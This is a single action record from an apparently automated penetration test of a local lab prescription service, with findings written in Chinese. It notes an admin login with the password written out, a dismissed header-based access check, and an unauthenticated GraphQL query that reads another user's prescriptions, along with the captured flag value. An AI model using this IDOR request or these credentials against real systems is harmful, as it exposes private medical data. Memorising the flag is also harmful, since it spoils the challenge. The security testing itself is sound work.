# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"close":[{"id":"t4","outcome":"resolved","reason":"POST /login {\"username\":\"admin\",\"password\":\"!@ED#\"} 返回 200 {\"message\":\"Login successful\",\"userID\":1} 并下发 Set-Cookie: session=...（HttpOnly）；用该 Cookie GET /view_prescriptions 返回 200，页面标题 \"View admin's Prescriptions\"，已获得有效登录态。另外无凭据时 /view_prescriptions 仍为 401，确认会话有效。","refs":["call_c0809c6164f5440ca8f0671e","call_2bdbe66869b9420492538f1f"]},{"id":"t2","outcome":"dismissed","reason":"有区分力对照：以 admin 会话（userID=1）请求 GET /view_prescriptions 并额外携带 X-User-ID: 2，响应仍为 \"View admin's Prescriptions\"（当前会话用户），页面内 JS 用服务端注入的 userID 调 /graphql；该路由不接受 user_id 参数，不存在此页面上的参数越权。真正的越权点在无认证的 POST /graphql getPrescriptions(userId)（已由 t3 验证）。","refs":["call_2bdbe66869b9420492538f1f"]},{"id":"t3","outcome":"resolved","reason":"未携带任何 Cookie 的 POST http://127.0.0.1:5003/graphql，体为 {\"query\":\"{ getPrescriptions(userId: 1) { id userId prescriptionDetails flag } }\"}，返回 200 与 89 条 admin 处方，id=43 的 flag 字段为 flag{35e71c8c-88aa-427c-affe-d1dbd5cdbda9}；证据已沉淀并以 CRITICAL 上报风险库。","refs":["graphql_unauth_idor_flag","call_9a5bb5a5312e413fb4c54426"]}]}}
```

